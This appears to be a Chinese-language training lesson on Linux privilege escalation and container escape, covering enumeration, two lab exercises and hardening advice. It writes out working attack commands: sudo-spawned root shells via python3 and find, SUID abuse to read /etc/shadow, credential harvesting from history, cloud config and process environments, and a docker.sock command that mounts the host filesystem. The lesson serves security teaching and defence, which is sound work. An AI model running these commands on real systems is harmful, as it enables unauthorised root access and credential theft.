Linux 提权与容器逃逸
========================================

本节导学
----------------------------------------

学完本节，你能对一台拿到低权限 shell 的 Linux 主机逐项完成提权枚举，对 sudo、SUID、capabilities、定时任务、服务、内核六个方向各给出命令与判据，并亲手复现两个提权实验。前置知识是 ``basic/os`` 的进程与文件权限、``basic/code/shell`` 的管道与重定向。真实工作中，Linux 提权的成功率与"枚举是否完整"几乎成正比，找对配置错误比找对 exp 更快。

原理
----------------------------------------

Linux 的权限判断只看三样东西：进程的 uid/gid、目标文件的权限位、以及是否被授予 capability 或 sudo 规则。root 的 uid 为 0，绕过绝大部分检查，所以提权的唯一目标是"让某个进程以 uid 0 执行我控制的内容"。

可以类比成写字楼的权限体系：普通员工刷不开机房，但机房巡检机器人按一张"清单"去取工具，而清单放在谁都能改的公告栏上，改清单就等于拿到机房的钥匙。

因果链很直接：只要存在"以 root 运行的进程读取了普通用户可写的资源"，就存在提权。可写资源可以是脚本、配置、库文件、目录或环境变量，执行者可以是 cron、systemd 服务、sudo 执行的命令、SUID 程序。所有配置类提权都是这条链的实例。

分类与判断
----------------------------------------

- sudo 类：当前用户被允许以 root 执行某命令，判据是 ``sudo -l`` 输出里是否出现 ``NOPASSWD`` 与可逃逸的程序。
- SUID 类：文件带 SUID 位且程序能读文件、起 shell 或调用外部命令，判据是能否在 GTFOBins 找到对应条目。
- capability 类：二进制被授予 ``cap_setuid``、``cap_dac_read_search``、``cap_sys_admin``，判据是 ``getcap`` 的输出。
- 定时任务与服务类：root 的 cron 或 systemd 服务引用了用户可写路径，判据是脚本与 unit 文件的所有者与权限。
- 内核类：内核版本对应公开的本地提权 CVE，判据是内核版本与发行版补丁级别的双匹配。
- 容器类：进程处于容器命名空间且挂载了敏感路径或持有特权，判据是 cgroup、``capsh --print`` 与挂载表。

前置知识速查
----------------------------------------

- 身份与归属：``id`` 给出 uid、gid 与附加组，``sudo -l`` 给出可执行的 sudo 规则。
- SUID 的含义：``ls -l`` 里出现 ``s`` 位表示执行时以文件所有者身份运行。
- 能力模型：``capsh --print`` 或 ``grep Cap /proc/self/status`` 查看当前进程的能力集。
- 容器判据：``cat /proc/1/cgroup`` 与 ``ls -la /.dockerenv`` 出现任一即大概率在容器内。

环境准备
----------------------------------------

- 靶场：Ubuntu 虚拟机加一个普通用户 ``USER``，另备一份快照；容器实验用 docker 起一个 Ubuntu 容器。
- 工具：``linpeas.sh``、``pspy64``、GTFOBins 离线副本、``linux-exploit-suggester``。
- 前提：所有命令先以普通用户执行，遇到"权限不足"要区分是没权限还是目标不存在。

分步实操
----------------------------------------

第一步：建立环境画像
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    id; uname -a; cat /etc/os-release; sudo -l; ls -la /home

应看到：``sudo -l`` 里的 ``(ALL) NOPASSWD:`` 是最高优先级线索；``uname -a`` 的版本决定内核路线是否可行；``/home`` 下有其他用户目录说明可能存在可读的历史文件与 SSH 密钥。

第二步：sudo 检查
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    sudo -n -l; sudo -V

应看到：允许执行的命令若属于 ``vi``、``less``、``find``、``awk``、``tar``、``env``、``python``、``perl`` 这类可逃逸程序，直接等于 root。判据是"该命令能否在 GTFOBins 里找到 sudo 条目"；``sudo -V`` 的版本用于比对已知漏洞，例如 CVE-2021-3156。

第三步：SUID 与 capabilities
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    find / -xdev -perm -4000 -type f 2>/dev/null
    find / -xdev -perm -2000 -type f 2>/dev/null
    getcap -r / 2>/dev/null

应看到：非标准 SUID 程序是重点，例如自编译工具、备份包装脚本、旧版 ``nmap`` 或 ``vim``；发行版自带的 ``su``、``passwd``、``mount`` 一般不可直接利用。``cap_setuid=ep`` 挂在 ``python3`` 上时一行代码就能切 uid；``cap_dac_read_search`` 可读任意文件；``cap_sys_admin`` 在容器里直接等于逃逸能力。

第四步：定时任务与服务
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    ls -la /etc/cron* /var/spool/cron/crontabs 2>/dev/null
    systemctl list-units --type=service --state=running
    ./pspy64 -pf -i 1000

应看到：root 的 cron 调用用户可写脚本是最常见的提权点；``pspy`` 能观察到没有读权限的定时任务，这是它比只读 cron 文件更强的地方。判据是"执行者是否为 root"加"被调用的路径是否可写"。

第五步：内核与本地漏洞
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    uname -r
    ./linux-exploit-suggester.sh
    which gcc make

应看到：内核落在 Dirty Pipe、OverlayFS、polkit 等公开问题的范围内。判据是版本号与补丁号双匹配，只看版本容易误判；同时确认有 ``gcc`` 与 ``make`` 才谈得上现场编译。

第六步：凭据位置
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

::

    cat ~/.bash_history ~/.zsh_history 2>/dev/null; ls -la ~/.ssh
    cat ~/.git-credentials ~/.aws/credentials ~/.docker/config.json 2>/dev/null
    cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | sort -u

应看到：历史命令里的 ``mysql -p``、``sshpass -p`` 是明文口令的常见来源；``/proc/PID/environ`` 能读到同用户进程的环境变量，包括数据库连接串与令牌。

实验一：SUID 提权
----------------------------------------

目标：验证"SUID 程序调用外部命令会继承 root 身份"。

::

    # 以 root 准备实验环境
    cp /bin/cat /tmp/mysuid && chmod u+s /tmp/mysuid && ls -l /tmp/mysuid

应看到：权限位变成 ``-rwsr-xr-x``。用普通用户执行 ``/tmp/mysuid /etc/shadow``，能读出来说明 SUID 位生效。真实环境中的利用形态是找一个会调用 shell 或编辑器功能的 SUID 程序，例如以 SUID 运行的 ``less``，打开任意文件后在交互界面输入 ``!/bin/sh``，即得到一个 ``#`` 提示符，``id`` 返回 ``uid=0``。判读：如果只拿到普通用户 shell，说明程序在调用外部命令前主动降权，这条路作废。

实验二：sudo 配置错误
----------------------------------------

目标：复现"允许 sudo 执行解释器等于允许 root"。

::

    # 靶场专用：在 /etc/sudoers.d/lab 中写入
    USER ALL=(ALL) NOPASSWD: /usr/bin/python3
    # 普通用户执行
    sudo python3 -c 'import os; os.system("/bin/sh")'

应看到：直接得到 root shell。变体练习：把命令换成 ``find``，用 ``sudo find / -exec /bin/sh \; -quit`` 得到同样结果；把规则改成 ``/usr/bin/systemctl restart app*``，则可通过替换 unit 名称执行任意服务。

容器逃逸判据
----------------------------------------

先判断"是否在容器内"，再判断"容器给了多少特权"，最后才谈逃逸。

::

    cat /proc/1/cgroup; ls -la /.dockerenv
    capsh --print
    mount | grep -E "hostpath|kubelet|/var/run"
    ls -la /var/run/docker.sock
    # 若 socket 存在，一条命令即可把宿主机根目录挂进特权容器
    docker -H unix:///var/run/docker.sock run -v /:/host --privileged -it alpine chroot /host sh

- 判据一：挂了 ``/var/run/docker.sock``，可直接调 Docker API 起特权容器并挂载宿主机根目录。
- 判据二：``capsh --print`` 里有 ``cap_sys_admin``，可挂载宿主机磁盘，或利用 cgroup v1 的 ``release_agent`` 执行命令。
- 判据三：``hostPath`` 挂了 ``/`` 或 ``/var/lib/kubelet`` 可直接读写宿主机；``hostPID`` 加 ``cap_sys_ptrace`` 可注入宿主机进程；``/proc/sys/kernel/core_pattern`` 可写时核心转储可触发命令执行。

验证与判读
----------------------------------------

- 成功判据：``id`` 返回 ``uid=0``，或能写入只有 root 可写的位置，例如 ``/etc/sudoers.d/``。
- 失败先查三件事：sudo 是否需要口令；目标程序是否启动时降权；SELinux 或 AppArmor 是否拦截执行。
- 命令能跑但无回显：改用 ``sh -c 'id > /tmp/out'`` 写文件验证，避免输出被审计或终端吞掉。

常见坑
----------------------------------------

- ``sudo -l`` 直接失败：现象是要口令，原因是当前用户口令未知，先用 ``sudo -n -l`` 判断是否免密。
- ``find`` 扫 SUID 太慢：现象是几分钟无输出，原因是遍历了 ``/proc`` 与网络挂载，加 ``-xdev`` 限定文件系统。
- 改 cron 没生效：现象是等不到执行，原因是语法错误或脚本无执行权限，先看 ``journalctl -u cron``。
- 内核 exp 编译失败：现象是缺头文件，原因是没装 ``linux-headers``，换预编译版本或改走配置类路线。

练习
----------------------------------------

1. 在一台 Ubuntu 上列出全部 SUID 程序，用 GTFOBins 逐个核对哪些可直接提权。
2. 复现实验二，把 ``NOPASSWD`` 规则改成通配符形式，说明为什么通配符比具体路径更危险。
3. 用一个可写的 systemd unit 完成提权，记录 ``daemon-reload`` 与日志里的关键行。
4. 在 docker 容器里分别用 ``--privileged`` 与挂载 ``docker.sock`` 两种方式逃逸，对比所需条件。
5. 综合题：在启用 SELinux 的机器上重试一个 SUID 提权，解释为什么失败，并给出不依赖 SUID 的替代路径。

小结
----------------------------------------

原理是"以 root 运行的进程读了用户可写的资源"，判据是"执行者身份 + 路径可写性"，动作是按 sudo、SUID、能力、定时任务、服务、内核的顺序枚举。配置类问题永远优先于内核漏洞，因为它稳定、可复现、不影响业务。

修复
----------------------------------------

- 权限收敛：清理不必要的 SUID 与 capability，业务目录禁止低权限用户写入，``/etc/cron*`` 与 ``/etc/systemd`` 只允许 root 改。
- sudo 治理：用命令白名单而非通配符，禁用可逃逸的解释器，定期审计 ``sudo -l`` 的实际输出。
- 容器加固：禁止 ``--privileged``、禁止挂载运行时 socket、只读根文件系统、丢弃全部 capability 后按需添加。
- 补丁与审计：及时更新内核，启用 SELinux 或 AppArmor 并保持 enforcing；把 ``auditd`` 与 ``journalctl`` 输出集中存储，避免本地被清理后无法追溯。

参考链接
----------------------------------------

- `GTFOBins <https://gtfobins.github.io/>`_
- `PEASS-ng / linpeas <https://github.com/peass-ng/PEASS-ng>`_
- `Linux Capabilities 手册 <https://man7.org/linux/man-pages/man7/capabilities.7.html>`_
- `Kubernetes 安全文档 <https://kubernetes.io/docs/concepts/security/>`_